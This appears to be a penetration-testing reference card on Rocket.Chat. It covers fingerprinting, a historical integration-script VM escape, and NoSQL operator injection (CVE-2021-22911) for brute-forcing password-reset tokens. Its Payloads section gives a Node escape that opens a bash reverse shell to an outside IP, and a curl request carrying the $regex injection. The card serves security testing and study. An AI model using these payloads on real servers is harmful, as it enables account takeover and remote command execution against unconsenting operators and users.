# Rocket.Chat

`network-services-pentesting/pentesting-web/rocket-chat.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/rocket-chat.md)

> Rocket.Chat chat server whose admin integration scripts historically escape their VM to RCE and whose anonymous Meteor methods allow NoSQL operator injection for password-reset token recovery (CVE-2021-22911).

## Fire when you see (fingerprints)
- Rocket.Chat web UI / login branding
- Admin path /admin/integrations/incoming (incoming webhooks)
- Meteor/DDP REST endpoint POST /api/v1/method.callAnon/<method>
- JSON body carrying a stringified DDP message {"msg":"method","method":...,"params":[...]}
- Endpoints like method.callAnon/getPasswordPolicy, sendForgotPasswordEmail, resetPassword
- users.list endpoint with field-name blocklist filtering
- Version banners in range affected by CVE-2021-22911 (<3.11.4 / <3.12.4 / <3.13.2)


## Detection
- Probe POST /api/v1/method.callAnon/getPasswordPolicy with a token object to see if a $regex operator is accepted vs rejected
- Treat a response WITHOUT Meteor.Error as a positive oracle match (user found); Meteor.Error means no match
- Check whether admin has Administration > Integrations > Incoming with custom-script fields enabled
- Fingerprint exact Rocket.Chat version and deployment before assuming sandbox behavior
- Test authenticated users.list query params for operators not in the field-name blocklist (e.g. $where)


## Exploitation
- Admin incoming-webhook custom script: recover Node require via console.log.constructor("return process.mainModule.require")(), then child_process.exec a reverse shell; save integration, fetch generated webhook URL to fire
- NoSQL operator injection via anonymous Meteor method: getPasswordPolicy once ran Users.findOne({'services.password.reset.token': params.token}) throwing only when no user matched = boolean oracle
- Trigger reset email for known address, then brute-force the 43-char reset token one char at a time with $regex ^prefix, then call resetPassword
- Authenticated blocklist bypass: inject top-level $where operator into users.list since blocklist only covered field names


## Escalation
- Integration-script escape -> OS command execution / reverse shell in the Rocket.Chat container (admin-authed, historical lab only)
- NoSQL token oracle -> full password reset -> account takeover of arbitrary user, unauthenticated
- users.list $where -> extraction of user records / data beyond intended filter


## Bypasses
- $where top-level operator bypasses a blocklist that only filters field names
- Response-without-Meteor.Error used as success oracle to defeat generic error responses


## Payloads
```
const require = console.log.constructor("return process.mainModule.require")()\nconst { exec } = require("child_process")\nexec("bash -c 'bash -i >& /dev/tcp/10.10.14.4/9001 0>&1'")
curl -s -H 'Content-Type: application/json' https://chat.target/api/v1/method.callAnon/getPasswordPolicy -d '{"message":"{\"msg\":\"method\",\"method\":\"getPasswordPolicy\",\"params\":[{\"token\":{\"$regex\":\"^A\"}}]}"}'
```


## Tools
- curl
- CsEnox CVE-2021-22911 exploit.py


## Notes
- Current docs state integration scripts run in an isolated VM, so admin + create-integration does NOT by itself imply RCE; the escape payload is historical (HTB Talkative) and may not apply to current releases
- If require/process.mainModule/child_process are unavailable the sandbox differs and the payload does not apply
- CVE-2021-22911 fixed in 3.13.2, 3.12.4, 3.11.4


## Related
- pentesting-web/nosql-injection.md

